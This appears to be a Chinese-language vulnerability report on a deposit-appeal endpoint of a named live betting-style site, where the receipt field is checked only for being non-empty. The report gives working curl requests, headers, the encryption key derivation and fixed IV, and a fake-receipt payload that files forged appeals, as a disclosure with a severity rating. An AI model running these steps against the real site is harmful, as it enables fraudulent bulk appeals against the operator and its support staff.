# /hall/api/active/request_reward 入金申诉凭证题零核验（UPLOAD 型 answerType=1 只判非空）

## 一句话
「入金未到账申诉（Deposit Not Credited? — Payment Verification）」活动的凭证题 answerType=1 只做**非空字符串**校验，零真实性/归属/存在性核验：提交一个从不存在的假路径串即 `code:1` 并签发 rewardId、真实落库、消耗申请配额（requestTimes 3→2、todayTimes 0→1）。申诉进入人工审核，**不自动上分**，故定 medium。

## 前置条件（缺一不可）
1. 同后端 api_domain（响应头带 `x-env-go-biz-active-server-v2`），**不要打主站前端域**（/hall/api/* 会回 SPA 404/310B 假阴性）。
2. 一个**正式会员**自建会话：`session_key` + `uid`（accountType=2；guest 会停在试玩门）。
3. 加密通道：`k2 = md5(session_key + uid)[:16]`；AES-128-CBC / **PKCS7**；`IV = "5421698523412578"`；信封 `{"encryptString": base64(ciphertext)}`；头 `x-data-mode: json_cipher`、`Content-Type: application/json`、`token: <session_key>`。
4. 设备/站点头族：`siteCode: 2860`、`domain: pk177.win`、`currency: PKR`、`platformType: 6`、`x-device: 1-2`、`devicetype: PC_Windows`、`deviceModel: Windows`。
5. 一个**自己名下**的充值订单号（无需真实支付，超时未付单即可）。
6. 必须直连：`curl -sk --noproxy '*' --http2`（该域对平台代理常 TLS 断）。

## 复现步骤

### 0) 取活动 DTO（明文通道，先记配额基线）
```bash
curl -sk --noproxy '*' --http2 https://js.pk177.win/hall/api/active/get \
  -H 'x-data-mode: plain' -H 'Content-Type: application/json' \
  -H "token: <session_key>" -H 'siteCode: 2860' -H 'domain: pk177.win' \
  -H 'currency: PKR' -H 'platformType: 6' -H 'x-device: 1-2' \
  -H 'devicetype: PC_Windows' -H 'deviceModel: Windows' \
  -d '{"activeId":3252}'
```
判据（命中）：200 + `code:1`；`name="Deposit Not Credited? — Payment Verification"`；`questions=[{id:1,"Please enter the deposit order",answerType:0},{id:2,"Upload Payment Receipt",answerType:1}]`；`requestType=1`、`requestTimes=3`、`todayTimes=0`、`hasReceiveLogs=false`。

### 1) 阴性对照：只交订单号（跳过凭证题）
```json
{"activeId":3252,"answers":[{"id":1,"answer":"<自有订单号>"}]}
```
→ 200/95B `{"errorCode":41040,"code":0,"msg":"Number of application answers incorrect"}`（第一道门=答案条数硬校验）。
换 `x-device`（如 1-2→1-6）逐字重放应得到同一句，证明与设备态无关。

### 2) 阴性对照：两条齐备但凭证为空
```json
{"activeId":3252,"answers":[{"id":1,"answer":"<自有订单号>"},{"id":2,"answer":""}]}
```
→ 200/78B `{"errorCode":41040,"code":0,"msg":"Answer cannot be empty"}`（第二道门=仅非空，尚未涉真实性）。

### 3) 突破：凭证题传不存在的假路径
```json
{"activeId":3252,"answers":[{"id":1,"answer":"<自有订单号>"},{"id":2,"answer":"/upload/receipt/qa-nonexistent-82297.png"}]}
```
→ 200/149B `{"code":1,"msg":"返回成功","data":{"rewardId":30297495948}}`
（未上传任何文件、路径从未存在过，服务端未回 File not found / 凭证无效）

### 4) 证明真实落库（排除回显伪造）
重发步骤 0 的 active/get → `requestTimes=2`（原 3）、`todayTimes=1`（原 0）、`hasReceiveLogs=false`。

### 5) 资金面闭合（定级边界）
```
POST /hall/api/finance/claim/userInfo   (json_cipher)
POST /hall/api/member/v2/user/info      (json_cipher)
```
→ claim：`totalDeposit="0" totalWithdraw="0" claimAmount="0" last30DaysDeposit="0"`；user/info：`accountType=2 userStatus=1` 不变。
⇒ 申诉进入人工审核通道，**不自动上分**，不得按上分/critical 表述。

## 判据速记
| 观察 | 含义 |
|---|---|
| 条数不足 → `Number of application answers incorrect` | 第一道门是答案条数硬校验（挡住"只交订单号"） |
| id=2 空串 → `Answer cannot be empty` | 第二道门只判非空 |
| 假路径 → `code:1` + rewardId | 凭证零真实性/归属/存在性核验（核心） |
| 回读 requestTimes -1 / todayTimes +1 | 记录真实落库并消耗配额 |
| 余额/账户态不变 | 仅供人工审核，**非**自动上分 |

## 影响与边界
- 该活动是站方唯一的技术性防欺诈前置（凭证核验），实测形同虚设：一个真实/超时充值单号 + 任意非空字符串即可批量提交伪造申诉；该叶配额 requestTimes=3，可反复消耗，把「凭证真实性」完全转嫁给人工客服，构成申诉通道的业务逻辑绕过与批量滥用面。
- 严重度 medium：无自动资金跃迁，需人工审核兜底。

## 失败时常原因
1. 打了主站前端域（pk177.win / 5r.game）→ SPA 404/310B；必须打 `js.*` 同后端 api_domain。
2. 用 guest/试玩会话（accountType≠2）→ 停在试玩门，拿不到活动 DTO。
3. k2 派生错 / IV 错 / 用了 ZeroPadding 而非 PKCS7 / 未包 `encryptString` → 解密失败或"参数异常"。
4. 走了 mitm/平台代理 → TLS EOF、`code=000`，全阴性假结论。
5. `token` 头填随机假值或漏带 `siteCode/domain/currency` 头 → 网关 410099/41009 拦截。
6. activeId 用错站点（不同 siteCode 的活动 ID 不通用）→ 活动不存在/已过期。

## 证伪条件
- 若凭证题传假路径返回 "Answer cannot be empty" 或 "File not found/凭证无效"，本条不成立；
- 若回读 requestTimes/todayTimes 无变化，则"落库"不成立；
- 若后续出现余额非零增量，改按上分链路 critical 重开。